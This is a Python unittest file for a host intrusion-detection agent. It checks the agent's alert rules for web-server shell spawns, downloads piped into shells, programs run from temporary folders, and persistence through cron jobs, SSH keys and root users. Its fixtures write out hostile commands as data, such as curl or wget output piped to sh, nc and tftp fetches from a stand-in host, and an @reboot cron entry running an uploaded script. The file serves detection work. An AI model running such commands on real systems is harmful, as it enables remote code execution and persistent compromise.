"""Draco Agent D5/D6 (docs/adr/0013): telemetry and behaviour rules that only alert."""
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import time
import unittest

from draco_insomnis.agent.behaviour import ExecWatcher, diff, parse_listeners, parse_proc_event, persistence_snapshot
from draco_insomnis.agent.core import Agent, load_config
from draco_insomnis.agent.realtime import wait_for
from draco_insomnis.agent.rules import allowed, mask, on_exec, on_persistence

from fake_clamd import FakeClamd

NOW = 2_000_000_000


def ev(exe, cmd, parent="/usr/sbin/sshd", parent_user="root", user="root", pid=100, ppid=50, at=NOW):
    return {"pid": pid, "ppid": ppid, "exe": exe, "cmdline": cmd, "user": user, "parent_exe": parent, "parent_cmdline": parent,
            "parent_user": parent_user, "at": at}


class Rules(unittest.TestCase):
    def test_secrets_are_masked_and_lines_cut(self):
        self.assertEqual("mysql -u root -p***", mask("mysql -u root -pS3cr3tPass"))
        self.assertIn("password=***", mask("app --db password=hunter2 --x"))
        self.assertEqual("curl https://bob:***@example.com/x", mask("curl https://bob:pw123@example.com/x"))
        self.assertIn("***", mask("export TOKEN abcdefabcdefabcdefabcdefabcdefabcdef12"))
        self.assertLessEqual(len(mask("x" * 2000)), 301)

    def test_the_web_server_starting_a_shell(self):
        a = on_exec(ev("/usr/bin/bash", "bash -i", parent="/usr/sbin/php-fpm8.3", parent_user="www-data"), [])
        self.assertEqual(["web_shell_spawn"], [x["rule"] for x in a])
        self.assertEqual("high", a[0]["severity"])
        self.assertEqual([], on_exec(ev("/usr/bin/dash", "sh -c /usr/sbin/sendmail -t -i", parent="/usr/sbin/php-fpm8.3"), []), "mail() is not a finding")
        self.assertEqual([], on_exec(ev("/bin/sh", "sh -c '/usr/local/bin/php' 'artisan' schedule:finish > '/dev/null' 2>&1", parent="/usr/local/bin/php"), []),
                         "Laravel's scheduler is not a finding")
        self.assertEqual([], on_exec(ev("/usr/bin/bash", "bash", parent="/usr/sbin/sshd"), []), "an administrator's login shell is not")
        mine = [re.compile(r"/opt/tools/thumbs\.sh")]
        self.assertTrue(allowed("sh -c /opt/tools/thumbs.sh x", mine))
        self.assertEqual([], on_exec(ev("/bin/sh", "sh -c /opt/tools/thumbs.sh x", parent="/usr/sbin/apache2"), [], allow=mine), "allowed in the settings")
        self.assertEqual(["web_shell_spawn"], [x["rule"] for x in on_exec(ev("/usr/bin/python3.12", "python3 -c x", parent="/usr/bin/foo", parent_user="www-data"), [])],
                         "any program running as the web user")

    def test_a_download_piped_into_a_shell(self):
        self.assertEqual(["download_pipe_shell"], [x["rule"] for x in on_exec(ev("/bin/sh", "sh -c curl -s http://x.example/i | sh"), [])])
        recent = [{"pid": 101, "ppid": 50, "exe": "/usr/bin/wget", "cmdline": "wget -qO- http://x.example/i", "at": NOW - 1}]
        a = on_exec(ev("/bin/bash", "bash", ppid=50), recent)
        self.assertEqual(["download_pipe_shell"], [x["rule"] for x in a], "two siblings of the same parent, a second apart")
        self.assertEqual([], on_exec(ev("/bin/bash", "bash", ppid=51), recent), "another parent")
        self.assertEqual([], on_exec(ev("/bin/bash", "bash", ppid=50, at=NOW + 10), recent), "too long after")
        # 2-dic, MiniPC: a container healthcheck's curl and a «docker exec … sh» share the shim as parent.
        shim = "/usr/bin/containerd-shim-runc-v2"
        self.assertEqual([], on_exec(ev("/bin/sh", "sh -c command -v docker", parent=shim, ppid=50), recent),
                         "children of a container shim are unrelated to each other")

    def test_busybox_is_judged_by_the_command_it_runs(self):
        bb = "/bin/busybox"

        def after(sibling, exe, cmd, sibling_exe=bb):
            recent = [{"pid": 101, "ppid": 50, "exe": sibling_exe, "cmdline": sibling, "at": NOW - 1}]
            return [x["rule"] for x in on_exec(ev(exe, cmd, parent="/usr/bin/git"), recent)]

        # 30-dic, MiniPC: every push to a Forgejo in Alpine raised these, more than a thousand in four weeks.
        self.assertEqual([], after("/usr/bin/env bash hooks/pre-receive", "/bin/bash", "bash hooks/update refs/heads/main a b"))
        self.assertEqual([], after("/usr/bin/env bash hooks/pre-receive", bb, "/usr/bin/env bash hooks/post-receive"))
        self.assertEqual([], after("basename hooks/pre-receive", "/bin/bash", "bash ./hooks/pre-receive.d/gitea"))
        self.assertEqual([], after("mkdir -p /tmp/gitea", bb, "chmod 0700 /tmp/gitea"))
        # A real download is still one, however BusyBox is called, and also from a hook.
        for download in ("wget -qO- http://x.example/i", "/usr/bin/wget -qO- http://x.example/i", "busybox wget -qO- http://x.example/i",
                         "/bin/busybox busybox wget http://x.example/i", "nc x.example 80", "tftp -g x.example", "ftpget x.example i"):
            for exe, shell in (("/bin/bash", "bash"), (bb, "sh"), (bb, "-sh"), (bb, "/bin/ash"), (bb, "busybox sh")):
                self.assertEqual(["download_pipe_shell"], after(download, exe, shell), (download, shell))
        self.assertEqual(["download_pipe_shell"], after("curl -s http://x.example/i", bb, "sh", "/usr/bin/curl"))
        self.assertEqual(["download_pipe_shell"], after("", bb, ""), "what cannot be told still alerts")
        self.assertEqual(["download_pipe_shell"], after("wget -qO- http://x.example/i", "/bin/bash", "bash", "/bin/busybox.static"))
        self.assertEqual(["download_pipe_shell"], [x["rule"] for x in on_exec(ev(bb, "sh -c wget -qO- http://x.example/i | sh"), [])])
        # The web server starting BusyBox is still a finding, whatever the command.
        self.assertEqual(["web_shell_spawn"], [x["rule"] for x in on_exec(ev(bb, "wget http://x.example/i", parent="/usr/sbin/php-fpm8.3"), [])])

    def test_a_program_run_from_a_temporary_folder(self):
        self.assertEqual(["tmp_exec"], [x["rule"] for x in on_exec(ev("/tmp/.x/kworker", "kworker"), [])])
        self.assertEqual(["tmp_exec"], [x["rule"] for x in on_exec(ev("/dev/shm/a", "a"), [])])

    def test_persistence(self):
        self.assertEqual("new_ssh_key", on_persistence({"kind": "ssh_key", "path": "/root/.ssh/authorized_keys#ab", "what": "new", "at": NOW}, None)[0]["rule"])
        a = on_persistence({"kind": "cron", "path": "/etc/cron.d/x", "what": "new", "at": NOW}, None)[0]
        self.assertEqual(("persistence_new", "medium"), (a["rule"], a["severity"]))
        a = on_persistence({"kind": "cron", "path": "/etc/cron.d/x", "what": "new", "at": NOW}, NOW - 60)[0]
        self.assertEqual(("persistence_after_upload", "high"), (a["rule"], a["severity"]))
        self.assertEqual([], on_persistence({"kind": "cron", "path": "/etc/cron.d/x", "what": "removed", "at": NOW}, None))
        self.assertEqual("new_root_user", on_persistence({"kind": "root_user", "path": "/etc/passwd#toor", "what": "new", "at": NOW}, None)[0]["rule"])


class Parsers(unittest.TestCase):
    def test_process_connector_events(self):
        cn = struct.pack("=IIIIHH", 1, 1, 0, 0, 24, 0)
        exec_ev = struct.pack("=IIQ", 2, 0, 0) + struct.pack("=II", 4242, 4242) + b"\0" * 8
        fork_ev = struct.pack("=IIQ", 1, 0, 0) + struct.pack("=IIII", 1, 1, 2, 2)
        msg = lambda body: struct.pack("=IHHII", 16 + len(cn) + len(body), 3, 0, 0, 0) + cn + body  # noqa: E731
        self.assertEqual([4242], parse_proc_event(msg(exec_ev) + msg(fork_ev)))

    def test_listening_ports(self):
        text = ("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
                "   0: 00000000:0050 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1234 1\n"
                "   1: 0100007F:1F90 0100007F:D431 01 00000000:00000000 00:00000000 00000000     0        0 5678 1\n")
        self.assertEqual({"80": 1234}, parse_listeners(text), "only LISTEN rows")


class Baseline(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="draco-bh-")
        self.clamd = FakeClamd()
        cfg = load_config(None)
        cfg.update({"roots": [], "db": os.path.join(self.tmp, "a.db"), "quarantine": os.path.join(self.tmp, "q"), "clamd": self.clamd.address,
                    "socket": "", "token_file": os.path.join(self.tmp, "t"), "realtime": False, "behaviour_interval": 3600,
                    "dpkg_info": os.path.join(self.tmp, "no-dpkg")})
        self.agent = Agent(cfg)
        self.etc = os.path.join(self.tmp, "etc")
        os.makedirs(os.path.join(self.etc, "cron.d"))
        os.makedirs(os.path.join(self.tmp, "root", ".ssh"))
        self.keys = os.path.join(self.tmp, "root", ".ssh", "authorized_keys")
        with open(self.keys, "w") as f:
            f.write("ssh-ed25519 AAAAowner owner@home\n")
        with open(os.path.join(self.etc, "passwd"), "w") as f:
            f.write("root:x:0:0:root:/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n")
        self.agent.persistence_spec = {"cron": [self.etc + "/cron.d/*"], "ssh_key": [self.keys], "root_user": [self.etc + "/passwd"], "systemd": [], "preload": []}
        self.proc = os.path.join(self.tmp, "proc")
        os.makedirs(os.path.join(self.proc, "net"))
        self.tcp = os.path.join(self.proc, "net", "tcp")
        self.write_tcp([])
        self.agent.proc_root = self.proc

    def tearDown(self):
        self.agent.stop_behaviour()
        self.agent.store.close()
        self.clamd.close()
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write_tcp(self, ports):
        with open(self.tcp, "w") as f:
            f.write("  sl  local_address rem_address   st\n")
            for i, p in enumerate(ports):
                f.write("   %d: 00000000:%04X 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 %d 1\n" % (i, p, 9000 + i))

    def rules(self):
        return sorted(a["rule"] for a in self.agent.alerts("all"))

    def test_first_look_is_the_baseline_then_changes_alert_once(self):
        self.assertTrue(self.agent.behaviour_check()["baseline"])
        self.assertEqual([], self.rules(), "what is there at the first look is the baseline")
        with open(self.keys, "a") as f:
            f.write("ssh-rsa AAAAintruder x@y\n")
        with open(os.path.join(self.etc, "cron.d", "job"), "w") as f:
            f.write("* * * * * root /tmp/.x\n")
        with open(os.path.join(self.etc, "passwd"), "a") as f:
            f.write("toor:x:0:0::/root:/bin/sh\n")
        self.write_tcp([4444])
        out = self.agent.behaviour_check()
        self.assertEqual(4, out["alerts"])
        self.assertEqual(["new_listener", "new_root_user", "new_ssh_key", "persistence_new"], self.rules())
        with open(os.path.join(self.etc, "cron.d", "job"), "a") as f:
            f.write("# again\n")
        self.agent.behaviour_check()
        job = [a for a in self.agent.alerts("all") if a["details"].get("path", "").endswith("/job")]
        self.assertEqual(1, len(job), "the same alert again is a counter")
        self.assertEqual(2, job[0]["count"])
        self.agent._last_upload = int(time.time()) - 30
        with open(os.path.join(self.etc, "cron.d", "job2"), "w") as f:
            f.write("@reboot root /var/www/html/wp-content/uploads/x.sh\n")
        self.agent.behaviour_check()
        self.assertIn("persistence_after_upload", self.rules())
        self.assertEqual(1, self.agent.summary()["openHighAlerts"] >= 1)
        a = job[0]
        self.assertEqual("acknowledged", self.agent.ack_alert(a["id"], "ana")["status"])
        self.assertEqual(0, self.agent.store.verify_events()["broken"])

    def test_an_old_alert_is_answered_with_a_thousand_newer_ones(self):
        """30-dic, MiniPC: 376 old alerts were acknowledged, and the answer was «No open alert with that id»."""
        p = subprocess.Popen(["sleep", "30"])
        try:
            rows = [("al_old", 1, None), ("al_proc", 2, p.pid)] + [("al_new%d" % i, 100 + i, None) for i in range(1000)]
            with self.agent.store.tx() as db:
                db.executemany("INSERT INTO draco_alerts (id, rule, severity, title, details, akey, first_at, last_at, count, pid, status)"
                               " VALUES (?, 'tmp_exec', 'high', 't', '{}', ?, ?, ?, 1, ?, 'open')", [(i, i, at, at, pid) for i, at, pid in rows])
            after = self.agent.ack_alert("al_old", "ana")
            self.assertEqual(("al_old", "acknowledged", "ana"), (after["id"], after["status"], after["actedBy"]))
            self.assertIsNone(self.agent.ack_alert("al_old", "ana"), "it is no longer open")
            self.assertIsNone(self.agent.ack_alert("al_missing", "ana"))
            self.agent.proc_root = "/proc"
            code, after = self.agent.stop_alert_process("al_proc", "ana", "al_proc")
            self.assertEqual(("ok", "stopped"), (code, after["status"]))
            self.assertEqual(-15, p.wait(5))
        finally:
            if p.poll() is None:
                p.kill()
                p.wait()


class Execs(unittest.TestCase):
    def test_programs_that_start_are_seen_by_polling(self):
        got = []
        w = ExecWatcher(got.append, backend="poll", poll_seconds=0.2)
        self.assertEqual("poll", w.start())
        p = subprocess.Popen(["sleep", "2"])
        try:
            self.assertTrue(wait_for(lambda: any(e["pid"] == p.pid for e in got), 5), "the new process is reported")
            e = next(e for e in got if e["pid"] == p.pid)
            self.assertTrue(e["exe"].endswith("sleep"))
            self.assertEqual(os.getpid(), e["ppid"])
            self.assertTrue(e["parent_exe"])
        finally:
            p.kill()
            w.stop()

    def test_programs_that_start_are_seen_by_the_kernel_as_root(self):
        if os.geteuid() != 0:
            self.skipTest("the process connector needs root")
        got = []
        w = ExecWatcher(got.append, backend="netlink")
        if w.start() != "netlink":
            self.skipTest("no process connector here: %s" % w.error)
        try:
            time.sleep(1.5)  # in a container or WSL the switch to polling happens now, before our program starts
            p = subprocess.Popen(["sleep", "3"])
            # On a host the kernel's pids are ours; in a container or WSL they are not, and after a few
            # unreadable ones the watcher polls /proc instead. Either way the program is reported.
            self.assertTrue(wait_for(lambda: any(e["pid"] == p.pid for e in got), 8), "reported (%s, %s)" % (w.backend, w.error))
            self.assertIn(w.backend, ("netlink", "poll"))
            p.wait()
        finally:
            w.stop()

    def test_a_program_run_from_tmp_is_an_alert_and_can_be_stopped_with_approval(self):
        tmp = tempfile.mkdtemp(prefix="draco-ex-", dir="/tmp")
        clamd = FakeClamd()
        cfg = load_config(None)
        cfg.update({"roots": [], "db": os.path.join(tmp, "a.db"), "quarantine": os.path.join(tmp, "q"), "clamd": clamd.address, "socket": "",
                    "token_file": os.path.join(tmp, "t"), "realtime": False, "behaviour_interval": 3600, "exec_backend": "poll"})
        agent = Agent(cfg)
        agent.persistence_spec = {}
        agent.proc_root = "/proc"
        sleeper = os.path.join(tmp, "sleep")  # its own name: uutils' coreutils pick what to do by it
        shutil.copy(shutil.which("sleep"), sleeper)
        try:
            agent.start_behaviour()
            p = subprocess.Popen([sleeper, "30"])
            self.assertTrue(wait_for(lambda: any(a["rule"] == "tmp_exec" for a in agent.alerts()), 8), "alerted")
            a = next(a for a in agent.alerts() if a["rule"] == "tmp_exec")
            self.assertEqual(p.pid, a["details"]["pid"])
            self.assertEqual("confirmation_required", agent.stop_alert_process(a["id"], "ana", "yes")[0])
            self.assertIsNone(p.poll(), "nothing happens without the id typed again")
            code, after = agent.stop_alert_process(a["id"], "ana", a["id"])
            self.assertEqual("ok", code)
            self.assertEqual("stopped", after["status"])
            self.assertTrue(wait_for(lambda: p.poll() is not None, 5), "stopped")
            self.assertEqual("process_gone", agent.stop_alert_process(a["id"], "ana", a["id"])[0])
        finally:
            if p.poll() is None:
                p.kill()
            agent.stop_behaviour()
            agent.store.close()
            clamd.close()
            shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    unittest.main()
